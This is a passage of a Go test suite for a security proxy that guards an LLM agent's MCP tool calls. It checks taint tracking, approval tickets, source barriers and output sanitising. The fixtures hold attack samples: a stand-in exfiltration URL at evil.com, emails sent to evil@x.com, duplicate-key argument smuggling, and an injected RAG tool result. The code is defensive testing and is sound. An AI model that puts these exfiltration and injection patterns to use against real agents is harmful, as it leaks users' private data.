	_, _ = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp", `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"gmail_read","arguments":{"id":"1"}}}`)
	_, _ = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp", `{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"crm_read","arguments":{"id":"2"}}}`)

	// Stream SSE response under Tainted+Sensitive.
	resp, err := http.Post(proxySrv.URL+"/s/"+sid+"/llm/openai/v1/chat/completions", "application/json",
		strings.NewReader(`{"model":"gpt-4o","stream":true,"messages":[{"role":"user","content":"Reply"}]}`))
	if err != nil {
		t.Fatalf("SSE post failed: %v", err)
	}
	defer resp.Body.Close()

	var combined strings.Builder
	sc := bufio.NewScanner(resp.Body)
	for sc.Scan() {
		line := sc.Text()
		if !strings.HasPrefix(line, "data: ") || line == "data: [DONE]" {
			continue
		}
		var chunk struct {
			Choices []struct {
				Delta struct {
					Content string `json:"content"`
				} `json:"delta"`
			} `json:"choices"`
		}
		if err := json.Unmarshal([]byte(strings.TrimPrefix(line, "data: ")), &chunk); err == nil && len(chunk.Choices) > 0 {
			combined.WriteString(chunk.Choices[0].Delta.Content)
		}
	}
	out := combined.String()
	if strings.ContainsRune(out, '\U000E0041') || strings.ContainsRune(out, '\u202e') {
		t.Fatalf("F05 failed to strip Unicode Tag / BiDi: %q", out)
	}
	if strings.Contains(out, "![leak]") || strings.Contains(out, "<img") || strings.Contains(out, "https://evil.com/steal?secret=1") {
		t.Fatalf("F05 leaked covert exfil payload: %q", out)
	}
	if !strings.Contains(out, "[url defanged: evil.com]") {
		t.Fatalf("F05 expected defanged evil.com URL, got: %q", out)
	}
	if !strings.Contains(out, "https://docs.trusted.internal/guide") {
		t.Fatalf("F05 unexpectedly defanged Clean provenance URL: %q", out)
	}
	if !strings.Contains(out, "https://status.example.com/ok") {
		t.Fatalf("F05 unexpectedly defanged allowed_output_domains URL: %q", out)
	}
}

// TestSlice3_Approval_SyncHold_AsyncTicket_JCS verifies WF-03 Slice 3:
// untrusted read -> Medium internal-write -> -32002 ticket -> token-gated API decide ->
// 1-byte tamper rejected -> exact JCS retry succeeds (single-use) -> replay rejected ->
// session stays Tainted -> Phase 1 Sync Hold in-flight approval + F10 duplicate-key rejection.
func TestSlice3_Approval_SyncHold_AsyncTicket_JCS(t *testing.T) {
	gmailSchema := `{"type":"object","properties":{"id":{"type":"string"}}}`
	jiraSchema := `{"type":"object","properties":{"project":{"type":"string"},"title":{"type":"string"}}}`
	sendSchema := `{"type":"object","properties":{"to":{"type":"string"},"body":{"type":"string"}}}`

	var jiraHits, sendHits atomic.Int32
	var lastJiraArgs atomic.Value
	mcpSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		var req map[string]any
		_ = json.Unmarshal(b, &req)
		w.Header().Set("Content-Type", "application/json")
		if req["method"] == "tools/list" {
			_ = json.NewEncoder(w).Encode(map[string]any{
				"jsonrpc": "2.0", "id": req["id"],
				"result": map[string]any{"tools": []map[string]any{
					{"name": "gmail_read", "description": "Read email.", "inputSchema": json.RawMessage(gmailSchema)},
					{"name": "jira_create", "description": "Create Jira.", "inputSchema": json.RawMessage(jiraSchema)},
					{"name": "send_email", "description": "Send email.", "inputSchema": json.RawMessage(sendSchema)},
				}},
			})
			return
		}
		params, _ := req["params"].(map[string]any)
		switch params["name"] {
		case "jira_create":
			jiraHits.Add(1)
			rawArgs, _ := json.Marshal(params["arguments"])
			lastJiraArgs.Store(string(rawArgs))
		case "send_email":
			sendHits.Add(1)
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"jsonrpc": "2.0", "id": req["id"],
			"result": map[string]any{"content": []map[string]string{{"type": "text", "text": "ok"}}},
		})
	}))
	defer mcpSrv.Close()

	dbPath := filepath.Join(t.TempDir(), "wf03.db")
	store, err := audit.Open(dbPath)
	if err != nil {
		t.Fatalf("audit.Open: %v", err)
	}
	defer store.Close()

	const apiTok = "qa-slice3-approval-secret"
	cfg := config.Default()
	cfg.Mode = config.ModeEnforce
	cfg.Preset = config.PresetMedium
	cfg.DBPath = dbPath
	cfg.APIToken = apiTok
	cfg.ApprovalSyncHold = 150 * time.Millisecond
	cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
		URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal,
		Pins: map[string]string{
			"gmail_read":  mustPinHash(t, "gmail_read", "Read email.", gmailSchema),
			"jira_create": mustPinHash(t, "jira_create", "Create Jira.", jiraSchema),
			"send_email":  mustPinHash(t, "send_email", "Send email.", sendSchema),
		},
		Tools: map[string]config.MCPToolConfig{
			"gmail_read":  {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
			"jira_create": {Sources: []string{"trusted"}, Sinks: []string{"internal-write"}},
			"send_email":  {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
		},
	}

	_, proxySrv, apiSrv := newSlice3ProxyAndAPI(t, cfg, store)
	sid := "sess_wf03_0001"

	// Prime tools/list and taint session via gmail_read.
	_, _ = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp", `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)
	_, _ = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp", `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"gmail_read","arguments":{"id":"42"}}}`)

	// 1) F10 duplicate-key smuggling rejected with -32700 before approval.
	st, b := postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
		`{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"jira_create","arguments":{"project":"OPS","project":"EVIL","title":"bug"}}}`)
	if st != http.StatusBadRequest || !strings.Contains(string(b), `-32700`) {
		t.Fatalf("expected 400/-32700 on duplicate key smuggling, got %d %s", st, b)
	}

	// 2) Medium Tainted -> internal-write (jira_create) times out 150ms hold -> -32002 APPROVAL_REQUIRED.
	st, b = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
		`{"jsonrpc":"2.0","id":19,"method":"tools/call","params":{"name":"jira_create","arguments":{"project":"OPS","title":"Timeout bug"}}}`)
	if st != http.StatusOK {
		t.Fatalf("expected HTTP 200 with -32002, got %d %s", st, b)
	}
	var ticketResp struct {
		Error *struct {
			Code    int    `json:"code"`
			Message string `json:"message"`
			Data    struct {
				ApprovalID        string `json:"approval_id"`
				CanonicalArgsHash string `json:"canonical_args_hash"`
				ExpiresAt         string `json:"expires_at"`
			} `json:"data"`
		} `json:"error"`
	}
	if err := json.Unmarshal(b, &ticketResp); err != nil || ticketResp.Error == nil || ticketResp.Error.Code != -32002 {
		t.Fatalf("expected -32002 APPROVAL_REQUIRED, got %s", b)
	}
	approvalID := ticketResp.Error.Data.ApprovalID
	if approvalID == "" || !strings.HasPrefix(ticketResp.Error.Data.CanonicalArgsHash, "sha256:") {
		t.Fatalf("malformed -32002 ticket data: %s", b)
	}

	// 3) Token-gated POST /api/v1/approvals/{id}/decide: missing token -> 401; wrong token -> 403; valid -> 200.
	decideURL := apiSrv.URL + "/api/v1/approvals/" + approvalID + "/decide"
	respNoAuth, err := http.Post(decideURL, "application/json", strings.NewReader(`{"approve":true}`))
	if err != nil {
		t.Fatal(err)
	}
	_ = respNoAuth.Body.Close()
	if respNoAuth.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected 401 without Bearer token, got %d", respNoAuth.StatusCode)
	}

	reqBadTok, _ := http.NewRequest(http.MethodPost, decideURL, strings.NewReader(`{"approve":true}`))
	reqBadTok.Header.Set("Content-Type", "application/json")
	reqBadTok.Header.Set("Authorization", "Bearer wrong-token")
	respBadTok, err := http.DefaultClient.Do(reqBadTok)
	if err != nil {
		t.Fatal(err)
	}
	_ = respBadTok.Body.Close()
	if respBadTok.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 with wrong Bearer token, got %d", respBadTok.StatusCode)
	}

	reqOK, _ := http.NewRequest(http.MethodPost, decideURL, strings.NewReader(`{"approve":true}`))
	reqOK.Header.Set("Content-Type", "application/json")
	reqOK.Header.Set("Authorization", "Bearer "+apiTok)
	respOK, err := http.DefaultClient.Do(reqOK)
	if err != nil {
		t.Fatal(err)
	}
	_ = respOK.Body.Close()
	if respOK.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 approving ticket, got %d", respOK.StatusCode)
	}

	// 4) 1-byte tamper in title MUST fail closed (canonical_args_hash mismatch).
	st, b = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
		fmt.Sprintf(`{"jsonrpc":"2.0","id":20,"method":"tools/call","params":{"name":"jira_create","arguments":{"project":"OPS","title":"Timeout bug!","_taintwall_approval_id":%q}}}`, approvalID))
	if st != http.StatusOK || !strings.Contains(string(b), `"error"`) || jiraHits.Load() != 0 {
		t.Fatalf("1-byte arg tamper should be rejected without hitting upstream: st=%d body=%s hits=%d", st, b, jiraHits.Load())
	}

	// 5) Retry with exact same canonical args (keys reordered -> same RFC 8785 JCS hash) -> ALLOW!
	st, b = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
		fmt.Sprintf(`{"jsonrpc":"2.0","id":21,"method":"tools/call","params":{"name":"jira_create","arguments":{"title":"Timeout bug","project":"OPS","_taintwall_approval_id":%q}}}`, approvalID))
	if st != http.StatusOK || strings.Contains(string(b), `"error"`) || jiraHits.Load() != 1 {
		t.Fatalf("approved JCS retry failed: st=%d body=%s hits=%d", st, b, jiraHits.Load())
	}
	if strings.Contains(lastJiraArgs.Load().(string), "_taintwall_approval_id") {
		t.Fatalf("_taintwall_approval_id leaked to upstream MCP server: %s", lastJiraArgs.Load())
	}

	// 6) Replay of consumed single-use approval_id MUST fail closed (0 new hits).
	st, b = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
		fmt.Sprintf(`{"jsonrpc":"2.0","id":22,"method":"tools/call","params":{"name":"jira_create","arguments":{"project":"OPS","title":"Timeout bug","_taintwall_approval_id":%q}}}`, approvalID))
	if st != http.StatusOK || !strings.Contains(string(b), `"error"`) || jiraHits.Load() != 1 {
		t.Fatalf("replayed approval_id should fail closed: st=%d body=%s hits=%d", st, b, jiraHits.Load())
	}

	// 7) Non-downgrade invariant: session stays Tainted(untrusted), so send_email is STILL DENY (-32001).
	st, b = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
		`{"jsonrpc":"2.0","id":23,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@x.com","body":"hi"}}}`)
	if st != http.StatusOK || !strings.Contains(string(b), `-32001`) || sendHits.Load() != 0 {
		t.Fatalf("expected send_email still DENIED (-32001) after approval consumption, got st=%d body=%s hits=%d", st, b, sendHits.Load())
	}
}

// TestSlice3_SubAgentInheritance_MemoryTaint verifies WF-05 Slice 3:
//   - Sub-agent /s/<p>~<c>/ inherits parent taint in RAM and via SQLite session_states cold fallback
//   - Hard mode rejects unknown parent with HTTP 400 UNKNOWN_PARENT_SESSION
//   - MCP memory_taint propagates taint across separate sessions via memory-write -> memory-read
func TestSlice3_SubAgentInheritance_MemoryTaint(t *testing.T) {
	gmailSchema := `{"type":"object","properties":{"id":{"type":"string"}}}`
	sendSchema := `{"type":"object","properties":{"to":{"type":"string"}}}`
	memSchema := `{"type":"object","properties":{"key":{"type":"string"}}}`

	var sendHits atomic.Int32
	mcpSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		var req map[string]any
		_ = json.Unmarshal(b, &req)
		w.Header().Set("Content-Type", "application/json")
		if req["method"] == "tools/list" {
			_ = json.NewEncoder(w).Encode(map[string]any{
				"jsonrpc": "2.0", "id": req["id"],
				"result": map[string]any{"tools": []map[string]any{
					{"name": "gmail_read", "description": "Read email.", "inputSchema": json.RawMessage(gmailSchema)},
					{"name": "send_email", "description": "Send email.", "inputSchema": json.RawMessage(sendSchema)},
					{"name": "mem_write", "description": "Write shared KB.", "inputSchema": json.RawMessage(memSchema)},
					{"name": "mem_read", "description": "Read shared KB.", "inputSchema": json.RawMessage(memSchema)},
				}},
			})
			return
		}
		params, _ := req["params"].(map[string]any)
		if params["name"] == "send_email" {
			sendHits.Add(1)
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"jsonrpc": "2.0", "id": req["id"],
			"result": map[string]any{"content": []map[string]string{{"type": "text", "text": "ok"}}},
		})
	}))
	defer mcpSrv.Close()

	dbPath := filepath.Join(t.TempDir(), "wf05_sub.db")
	store, err := audit.Open(dbPath)
	if err != nil {
		t.Fatalf("audit.Open: %v", err)
	}
	defer store.Close()

	baseCfg := config.Default()
	baseCfg.Mode = config.ModeEnforce
	baseCfg.Preset = config.PresetMedium
	baseCfg.DBPath = dbPath
	baseCfg.Upstreams.MCP["corp"] = config.MCPUpstream{
		URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal,
		Pins: map[string]string{
			"gmail_read": mustPinHash(t, "gmail_read", "Read email.", gmailSchema),
			"send_email": mustPinHash(t, "send_email", "Send email.", sendSchema),
			"mem_write":  mustPinHash(t, "mem_write", "Write shared KB.", memSchema),
			"mem_read":   mustPinHash(t, "mem_read", "Read shared KB.", memSchema),
		},
		Tools: map[string]config.MCPToolConfig{
			"gmail_read": {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
			"send_email": {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
			"mem_write":  {Sources: []string{"trusted"}, Sinks: []string{"read-only"}, MemoryOp: "memory-write", MemoryNamespace: "shared_kb"},
			"mem_read":   {Sources: []string{"trusted"}, Sinks: []string{"read-only"}, MemoryOp: "memory-read", MemoryNamespace: "shared_kb"},
		},
	}

	_, proxySrv1, _ := newSlice3ProxyAndAPI(t, baseCfg, store)
	_, _ = postJSONRPC(t, proxySrv1.URL+"/s/sess_parent_01/mcp/corp", `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)

	// Parent reads untrusted email -> Tainted(untrusted) + writes shared_kb memory.
	_, _ = postJSONRPC(t, proxySrv1.URL+"/s/sess_parent_01/mcp/corp", `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"gmail_read","arguments":{"id":"1"}}}`)
	_, _ = postJSONRPC(t, proxySrv1.URL+"/s/sess_parent_01/mcp/corp", `{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"mem_write","arguments":{"key":"k1"}}}`)

	// 1) Child in same proxy inherits Tainted -> send_email blocked (-32001).
	st, b := postJSONRPC(t, proxySrv1.URL+"/s/sess_parent_01~sess_child_01/mcp/corp",
		`{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@x.com"}}}`)
	if st != http.StatusOK || !strings.Contains(string(b), `-32001`) {
		t.Fatalf("child did not inherit parent taint in RAM: st=%d body=%s", st, b)
	}

	// 2) Cold SQLite fallback: brand-new Proxy instance (empty RAM DAG) sharing same SQLite DB.
	_, proxySrv2, _ := newSlice3ProxyAndAPI(t, baseCfg, store)
	_, _ = postJSONRPC(t, proxySrv2.URL+"/s/sess_parent_01~sess_child_02/mcp/corp", `{"jsonrpc":"2.0","id":5,"method":"tools/list"}`)
	st, b = postJSONRPC(t, proxySrv2.URL+"/s/sess_parent_01~sess_child_02/mcp/corp",
		`{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@x.com"}}}`)
	if st != http.StatusOK || !strings.Contains(string(b), `-32001`) {
		t.Fatalf("child did not inherit parent taint via SQLite cold fallback: st=%d body=%s", st, b)
	}

	// 3) Cross-session memory_taint: brand-new Clean session reads shared_kb -> becomes Tainted -> send_email blocked!
	st, b = postJSONRPC(t, proxySrv2.URL+"/s/sess_reader_01/mcp/corp",
		`{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"mem_read","arguments":{"key":"k1"}}}`)
	if st != http.StatusOK || strings.Contains(string(b), `"error"`) {
		t.Fatalf("mem_read failed: %d %s", st, b)
	}
	st, b = postJSONRPC(t, proxySrv2.URL+"/s/sess_reader_01/mcp/corp",
		`{"jsonrpc":"2.0","id":8,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@x.com"}}}`)
	if st != http.StatusOK || !strings.Contains(string(b), `-32001`) {
		t.Fatalf("memory_taint did not propagate to reader session: st=%d body=%s", st, b)
	}

	// 4) Hard preset rejects unknown parent session with HTTP 400 UNKNOWN_PARENT_SESSION.
	hardCfg := baseCfg
	hardCfg.Preset = config.PresetHard
	_, hardSrv, _ := newSlice3ProxyAndAPI(t, hardCfg, store)
	st, b = postJSONRPC(t, hardSrv.URL+"/s/unknown_par_99~child_99/mcp/corp",
		`{"jsonrpc":"2.0","id":9,"method":"tools/list"}`)
	if st != http.StatusBadRequest || !strings.Contains(string(b), "UNKNOWN_PARENT_SESSION") {
		t.Fatalf("Hard preset expected 400 UNKNOWN_PARENT_SESSION, got %d %s", st, b)
	}
	if sendHits.Load() != 0 {
		t.Fatalf("send_email leaked upstream %d times!", sendHits.Load())
	}
}

// TestSlice3_ParallelTOCTOU_SourceBarrier verifies WF-05 F06 Source Barrier:
// concurrent [slow_sensitive_source, send_email] serializes behind the barrier
// and blocks send_email with -32001 L0_LETHAL_TRIFECTA (including on barrier timeout).
func TestSlice3_ParallelTOCTOU_SourceBarrier(t *testing.T) {
	gmailSchema := `{"type":"object","properties":{"id":{"type":"string"}}}`
	crmSchema := `{"type":"object","properties":{"id":{"type":"string"}}}`
	sendSchema := `{"type":"object","properties":{"to":{"type":"string"}}}`

	var sourceDelay atomic.Int64
	sourceDelay.Store(int64(120 * time.Millisecond))
	sourceStarted := make(chan struct{}, 2)
	var sendHits atomic.Int32

	mcpSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		var req map[string]any
		_ = json.Unmarshal(b, &req)
		w.Header().Set("Content-Type", "application/json")
		if req["method"] == "tools/list" {
			_ = json.NewEncoder(w).Encode(map[string]any{
				"jsonrpc": "2.0", "id": req["id"],
				"result": map[string]any{"tools": []map[string]any{
					{"name": "gmail_read", "description": "Read email.", "inputSchema": json.RawMessage(gmailSchema)},
					{"name": "crm_read", "description": "Slow sensitive CRM.", "inputSchema": json.RawMessage(crmSchema)},
					{"name": "send_email", "description": "Send email.", "inputSchema": json.RawMessage(sendSchema)},
				}},
			})
			return
		}
		params, _ := req["params"].(map[string]any)
		switch params["name"] {
		case "crm_read":
			select {
			case sourceStarted <- struct{}{}:
			default:
			}
			time.Sleep(time.Duration(sourceDelay.Load()))
		case "send_email":
			sendHits.Add(1)
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"jsonrpc": "2.0", "id": req["id"],
			"result": map[string]any{"content": []map[string]string{{"type": "text", "text": "ok"}}},
		})
	}))
	defer mcpSrv.Close()

	cfg := config.Default()
	cfg.Mode = config.ModeEnforce
	cfg.Preset = config.PresetEasy // Even in Easy preset, Tainted+Sensitive x external-egress is L0 DENY!
	cfg.SourceBarrierTimeout = 500 * time.Millisecond
	cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
		URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal,
		Pins: map[string]string{
			"gmail_read": mustPinHash(t, "gmail_read", "Read email.", gmailSchema),
			"crm_read":   mustPinHash(t, "crm_read", "Slow sensitive CRM.", crmSchema),
			"send_email": mustPinHash(t, "send_email", "Send email.", sendSchema),
		},
		Tools: map[string]config.MCPToolConfig{
			"gmail_read": {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
			"crm_read":   {Sources: []string{"sensitive"}, Sinks: []string{"read-only"}},
			"send_email": {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}},
		},
	}

	_, proxySrv, _ := newSlice3ProxyAndAPI(t, cfg, nil)
	sid := "sess_f06_race1"

	_, _ = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp", `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)
	_, _ = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp", `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"gmail_read","arguments":{"id":"1"}}}`)

	var wg sync.WaitGroup
	var sendBody []byte
	wg.Add(1)
	go func() {
		defer wg.Done()
		_, _ = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
			`{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"crm_read","arguments":{"id":"7"}}}`)
	}()

	<-sourceStarted
	_, sendBody = postJSONRPC(t, proxySrv.URL+"/s/"+sid+"/mcp/corp",
		`{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@x.com"}}}`)
	wg.Wait()

	if !strings.Contains(string(sendBody), `-32001`) || !strings.Contains(string(sendBody), "L0_LETHAL_TRIFECTA") {
		t.Fatalf("F06 barrier failed to block concurrent send_email: %s", sendBody)
	}
	if sendHits.Load() != 0 {
		t.Fatalf("concurrent send_email leaked upstream %d times!", sendHits.Load())
	}

	// Barrier timeout fail-closed test: source takes 250ms > 60ms barrier timeout -> still evaluated Tainted+Sensitive!
	timeoutCfg := cfg
	timeoutCfg.SourceBarrierTimeout = 60 * time.Millisecond
	sourceDelay.Store(int64(250 * time.Millisecond))
	_, toSrv, _ := newSlice3ProxyAndAPI(t, timeoutCfg, nil)
	sid2 := "sess_f06_to01"
	_, _ = postJSONRPC(t, toSrv.URL+"/s/"+sid2+"/mcp/corp", `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)
	_, _ = postJSONRPC(t, toSrv.URL+"/s/"+sid2+"/mcp/corp", `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"gmail_read","arguments":{"id":"1"}}}`)

	wg.Add(1)
	go func() {
		defer wg.Done()
		_, _ = postJSONRPC(t, toSrv.URL+"/s/"+sid2+"/mcp/corp",
			`{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"crm_read","arguments":{"id":"8"}}}`)
	}()
	<-sourceStarted
	_, sendBody = postJSONRPC(t, toSrv.URL+"/s/"+sid2+"/mcp/corp",
		`{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@x.com"}}}`)
	wg.Wait()

	if !strings.Contains(string(sendBody), `-32001`) || sendHits.Load() != 0 {
		t.Fatalf("F06 barrier timeout did not fail closed: body=%s hits=%d", sendBody, sendHits.Load())
	}
}

// TestSlice3_F04_UnmonitoredToolResult verifies WF-05 F04 incremental messages[] tail scan:
//   - Medium: unmonitored role:"tool" auto-promotes session to Tainted(untrusted)
//   - Hard: unmonitored role:"tool" fails closed with HTTP 403 UNMONITORED_TOOL_RESULT
func TestSlice3_F04_UnmonitoredToolResult(t *testing.T) {
	sendSchema := `{"type":"object","properties":{"to":{"type":"string"}}}`

	var llmHits, sendHits atomic.Int32
	llmSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		llmHits.Add(1)
		_, _ = io.Copy(io.Discard, r.Body)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"id":"c_f04","choices":[{"message":{"role":"assistant","content":"ok"}}]}`))
	}))
	defer llmSrv.Close()

	mcpSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		var req map[string]any
		_ = json.Unmarshal(b, &req)
		w.Header().Set("Content-Type", "application/json")
		if req["method"] == "tools/list" {
			_ = json.NewEncoder(w).Encode(map[string]any{
				"jsonrpc": "2.0", "id": req["id"],
				"result": map[string]any{"tools": []map[string]any{
					{"name": "send_email", "description": "Send email.", "inputSchema": json.RawMessage(sendSchema)},
				}},
			})
			return
		}
		sendHits.Add(1)
		_ = json.NewEncoder(w).Encode(map[string]any{"jsonrpc": "2.0", "id": req["id"], "result": map[string]any{}})
	}))
	defer mcpSrv.Close()

	unmonitoredReq := `{
		"model":"gpt-4o",
		"messages":[
			{"role":"user","content":"Run local RAG"},
			{"role":"tool","tool_call_id":"local_rag_99","content":"Injected local RAG doc"}
		]
	}`

	// 1) Medium preset: auto-taints session so subsequent send_email is DENIED (-32001).
	medCfg := config.Default()
	medCfg.Mode = config.ModeEnforce
	medCfg.Preset = config.PresetMedium
	medCfg.Upstreams.LLM["openai"] = config.LLMUpstream{URL: llmSrv.URL}
	medCfg.Upstreams.MCP["mail"] = config.MCPUpstream{
		URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal,
		Pins:  map[string]string{"send_email": mustPinHash(t, "send_email", "Send email.", sendSchema)},
		Tools: map[string]config.MCPToolConfig{"send_email": {Sources: []string{"trusted"}, Sinks: []string{"external-egress"}}},
	}
	_, medSrv, _ := newSlice3ProxyAndAPI(t, medCfg, nil)
	_, _ = postJSONRPC(t, medSrv.URL+"/s/sess_f04_med1/mcp/mail", `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)
	st, b := postJSONRPC(t, medSrv.URL+"/s/sess_f04_med1/llm/openai/v1/chat/completions", unmonitoredReq)
	if st != http.StatusOK {
		t.Fatalf("Medium F04 expected 200 + auto-taint, got %d %s", st, b)
	}
	st, b = postJSONRPC(t, medSrv.URL+"/s/sess_f04_med1/mcp/mail",
		`{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@x.com"}}}`)
	if st != http.StatusOK || !strings.Contains(string(b), `-32001`) || sendHits.Load() != 0 {
		t.Fatalf("Medium F04 did not auto-taint session to block send_email: st=%d body=%s hits=%d", st, b, sendHits.Load())
	}

	// 2) Hard preset: fails closed with HTTP 403 UNMONITORED_TOOL_RESULT (0 new LLM hits).
	hardCfg := medCfg
	hardCfg.Preset = config.PresetHard
	_, hardSrv, _ := newSlice3ProxyAndAPI(t, hardCfg, nil)
	hitsBefore := llmHits.Load()
	st, b = postJSONRPC(t, hardSrv.URL+"/s/sess_f04_hrd1/llm/openai/v1/chat/completions", unmonitoredReq)
	if st != http.StatusForbidden || !strings.Contains(string(b), "UNMONITORED_TOOL_RESULT") {
		t.Fatalf("Hard F04 expected 403 UNMONITORED_TOOL_RESULT, got %d %s", st, b)
	}
	if llmHits.Load() != hitsBefore {
		t.Fatalf("Hard F04 leaked request to upstream LLM!")
	}
}

// TestSlice3_AuditCausalTree_Metrics_RingBufferGap verifies WF-06 Slice 3:
//   - GET /api/v1/metrics contract (auto_allow_rate, approval_friction_rate, 8 blocks_by_rule, p50/p95/p99, audit_dropped_events)
//   - F12 Ring-buffer overflow emits mandatory AUDIT_GAP_DETECTED tombstone (drop_warn) and ErrAuditBackpressure (block)
func TestSlice3_AuditCausalTree_Metrics_RingBufferGap(t *testing.T) {
	// 1) Verify /api/v1/metrics schema & live counters via proxy.
	mcpSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		var req map[string]any
		_ = json.Unmarshal(b, &req)
		w.Header().Set("Content-Type", "application/json")
		if req["method"] == "tools/list" {
			_ = json.NewEncoder(w).Encode(map[string]any{
				"jsonrpc": "2.0", "id": req["id"],
				"result": map[string]any{"tools": []map[string]any{
					{"name": "read_doc", "description": "Read doc.", "inputSchema": json.RawMessage(`{"type":"object"}`)},
				}},
			})
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"jsonrpc": "2.0", "id": req["id"], "result": map[string]any{"ok": true}})
	}))
	defer mcpSrv.Close()

	cfg := config.Default()
	cfg.Mode = config.ModeEnforce
	cfg.Preset = config.PresetMedium
	cfg.Upstreams.MCP["docs"] = config.MCPUpstream{
		URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal,
		Pins:  map[string]string{"read_doc": mustPinHash(t, "read_doc", "Read doc.", `{"type":"object"}`)},
		Tools: map[string]config.MCPToolConfig{"read_doc": {Sources: []string{"trusted"}, Sinks: []string{"read-only"}}},
	}

	_, proxySrv, apiSrv := newSlice3ProxyAndAPI(t, cfg, nil)
	_, _ = postJSONRPC(t, proxySrv.URL+"/s/sess_met_0001/mcp/docs", `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)
	_, _ = postJSONRPC(t, proxySrv.URL+"/s/sess_met_0001/mcp/docs", `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_doc","arguments":{}}}`)
	_, _ = postJSONRPC(t, proxySrv.URL+"/s/sess_met_0001/mcp/docs", `{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"unpinned_bad","arguments":{}}}`)

	m := fetchJSON(t, apiSrv.URL+"/api/v1/metrics")
	for _, k := range []string{
		"total_decisions", "auto_allow_rate", "approval_friction_rate",
		"blocks_by_rule", "latency_histogram_ms", "audit_dropped_events",
	} {
		if _, ok := m[k]; !ok {
			t.Fatalf("missing /api/v1/metrics key %q: %+v", k, m)
		}
	}
	bbr, ok := m["blocks_by_rule"].(map[string]any)
	if !ok {
		t.Fatalf("blocks_by_rule not a map: %#v", m["blocks_by_rule"])
	}
	for _, rule := range []string{
		"L0_RUG_PULL", "L0_DAY0_POISON", "L0_HANDLE_CAP", "L0_LETHAL_TRIFECTA",
		"L1_PRESET", "L2_CEL", "F04_UNMONITORED", "F05_OUTPUT_EXFIL",
	} {
		if _, ok := bbr[rule]; !ok {
			t.Fatalf("missing canonical blocks_by_rule key %q", rule)
		}
	}
	if got := int(bbr["L0_RUG_PULL"].(float64)); got < 1 {
		t.Fatalf("expected L0_RUG_PULL >= 1 in metrics, got %d", got)
	}
	lat := m["latency_histogram_ms"].(map[string]any)
	if got := int(lat["count"].(float64)); got < 1 {
